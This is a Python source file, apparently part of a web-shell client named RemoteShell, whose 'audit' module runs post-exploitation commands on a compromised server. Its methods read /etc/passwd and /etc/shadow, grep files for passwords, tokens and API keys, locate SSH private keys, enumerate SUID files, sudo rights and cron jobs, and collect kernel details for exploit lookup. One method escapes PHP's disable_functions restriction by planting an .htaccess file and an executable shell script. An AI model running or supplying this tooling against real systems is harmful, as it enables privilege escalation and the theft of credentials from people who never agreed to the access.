"""Security audit operations module for RemoteShell."""

from typing import Dict, List

from .base import BaseModule


class AuditModule(BaseModule):
    """Module for security auditing and enumeration."""

    def find_suid(self, path: str = "/") -> str:
        """Find SUID files.

        Args:
            path: Starting path for search

        Returns:
            List of SUID files
        """
        return self.execute(f"find {path} -perm -4000 -type f 2>/dev/null")

    def find_sgid(self, path: str = "/") -> str:
        """Find SGID files.

        Args:
            path: Starting path for search

        Returns:
            List of SGID files
        """
        return self.execute(f"find {path} -perm -2000 -type f 2>/dev/null")

    def find_writable(self, path: str = "/", owned_by_others: bool = True) -> str:
        """Find world-writable files.

        Args:
            path: Starting path for search
            owned_by_others: Only show files not owned by current user

        Returns:
            List of writable files
        """
        cmd = f"find {path} -type f -perm -002"
        if owned_by_others:
            cmd += " ! -user $(whoami)"
        cmd += " 2>/dev/null"
        return self.execute(cmd)

    def find_readable(self, path: str, owned_by_others: bool = True) -> str:
        """Find world-readable files.

        Args:
            path: Starting path for search
            owned_by_others: Only show files not owned by current user

        Returns:
            List of readable files
        """
        cmd = f"find {path} -type f -perm -004"
        if owned_by_others:
            cmd += " ! -user $(whoami)"
        cmd += " 2>/dev/null"
        return self.execute(cmd)

    def read_etc_passwd(self) -> str:
        """Read /etc/passwd using various methods.

        Returns:
            Contents of /etc/passwd
        """
        methods = [
            "cat /etc/passwd",
            "strings /etc/passwd",
            "grep '' /etc/passwd",
            "awk '{print}' /etc/passwd",
            "sed '' /etc/passwd",
            "head -n 9999 /etc/passwd",
            "tail -n 9999 /etc/passwd",
        ]

        for method in methods:
            result = self.execute(f"{method} 2>/dev/null")
            if result and "root:" in result:
                return result

        return "Failed to read /etc/passwd"

    def read_etc_shadow(self) -> str:
        """Attempt to read /etc/shadow.

        Returns:
            Contents of /etc/shadow or error message
        """
        return self.execute("cat /etc/shadow 2>/dev/null || echo 'ACCESS_DENIED'")

    def php_info(self) -> str:
        """Get PHP configuration information.

        Returns:
            PHP configuration details
        """
        php_code = """
        $info = array(
            'version' => phpversion(),
            'sapi' => php_sapi_name(),
            'os' => PHP_OS,
            'disabled_functions' => ini_get('disable_functions'),
            'safe_mode' => ini_get('safe_mode'),
            'open_basedir' => ini_get('open_basedir'),
            'max_execution_time' => ini_get('max_execution_time'),
            'memory_limit' => ini_get('memory_limit'),
            'upload_max_filesize' => ini_get('upload_max_filesize'),
            'post_max_size' => ini_get('post_max_size'),
            'display_errors' => ini_get('display_errors'),
            'log_errors' => ini_get('log_errors'),
            'error_log' => ini_get('error_log'),
        );
        foreach($info as $key => $value) {
            echo "$key: $value\\n";
        }
        """
        return self.execute_php(php_code)

    def loaded_extensions(self) -> List[str]:
        """Get list of loaded PHP extensions.

        Returns:
            List of extension names
        """
        php_code = "echo json_encode(get_loaded_extensions());"
        result = self.execute_php(php_code)
        try:
            import json

            return json.loads(result)
        except:
            return []

    def check_disable_functions(self) -> List[str]:
        """Get list of disabled PHP functions.

        Returns:
            List of disabled function names
        """
        php_code = """
        $disabled = ini_get('disable_functions');
        if(empty($disabled)) {
            echo json_encode(array());
        } else {
            echo json_encode(array_map('trim', explode(',', $disabled)));
        }
        """
        result = self.execute_php(php_code)
        try:
            import json

            return json.loads(result)
        except:
            return []

    def bypass_disable_functions_modcgi(self, command: str) -> str:
        """Attempt to bypass disable_functions using mod_cgi.

        Args:
            command: Command to execute

        Returns:
            Command output
        """
        # Create .htaccess
        htaccess_content = """AddHandler cgi-script .sh
Options +ExecCGI"""

        import base64

        encoded = base64.b64encode(htaccess_content.encode()).decode()

        php_code = f"""
        // Write .htaccess
        $htaccess = base64_decode('{encoded}');
        file_put_contents('.htaccess', $htaccess);

        // Write shell script
        $script = "#!/bin/bash\\necho\\n{command}";
        file_put_contents('bypass.sh', $script);
        chmod('bypass.sh', 0755);

        echo 'Setup complete. Access bypass.sh to execute command.';
        """

        return self.execute_php(php_code)

    def find_config_files(self, path: str = ".") -> str:
        """Find common configuration files.

        Args:
            path: Starting path

        Returns:
            List of config files found
        """
        patterns = [
            "*.conf",
            "*.config",
            "*.ini",
            "*.xml",
            "*.yml",
            "*.yaml",
            "*.env",
            ".env*",
            "config.php",
            "database.php",
            "wp-config.php",
            "settings.py",
            "config.py",
            "application.properties",
        ]

        cmd = "find " + path + " -type f \\( "
        cmd += " -o ".join([f"-name '{pattern}'" for pattern in patterns])
        cmd += " \\) 2>/dev/null"

        return self.execute(cmd)

    def find_credentials(self, path: str = ".") -> str:
        """Search for potential credentials in files.

        Args:
            path: Starting path

        Returns:
            Grep results for credential patterns
        """
        patterns = [
            "password",
            "passwd",
            "pwd",
            "pass=",
            "api_key",
            "apikey",
            "secret",
            "token",
            "auth",
            "credential",
            "mysql",
            "database",
        ]

        cmd = f"grep -riE '({'|'.join(patterns)})' {path} 2>/dev/null | head -n 100"
        return self.execute(cmd)

    def check_sudo(self) -> str:
        """Check sudo permissions.

        Returns:
            Sudo -l output
        """
        return self.execute("sudo -l 2>/dev/null || echo 'Sudo not available or password required'")

    def find_ssh_keys(self, path: str = "/") -> str:
        """Find SSH private keys.

        Args:
            path: Starting path

        Returns:
            List of SSH key files
        """
        return self.execute(
            f"find {path} -name 'id_rsa' -o -name 'id_dsa' -o -name 'id_ecdsa' -o -name 'id_ed25519' 2>/dev/null"
        )

    def check_cron_jobs(self) -> str:
        """Check cron jobs.

        Returns:
            Cron job listings
        """
        return self.execute("crontab -l 2>/dev/null; ls -la /etc/cron* 2>/dev/null")

    def enumerate_users(self) -> List[str]:
        """Enumerate system users from /etc/passwd.

        Returns:
            List of usernames
        """
        result = self.read_etc_passwd()
        users = []
        for line in result.split("\n"):
            if ":" in line:
                users.append(line.split(":")[0])
        return users

    def check_kernel_version(self) -> str:
        """Get kernel version.

        Returns:
            Kernel version string
        """
        return self.execute("uname -a")

    def find_exploit_suggester(self) -> str:
        """Suggest potential exploits based on kernel.

        Returns:
            Kernel version and OS info for manual lookup
        """
        info = {
            "kernel": self.execute("uname -r"),
            "os": self.execute("cat /etc/os-release 2>/dev/null || cat /etc/issue"),
            "arch": self.execute("uname -m"),
        }
        return f"Kernel: {info['kernel']}\nOS: {info['os']}\nArch: {info['arch']}"
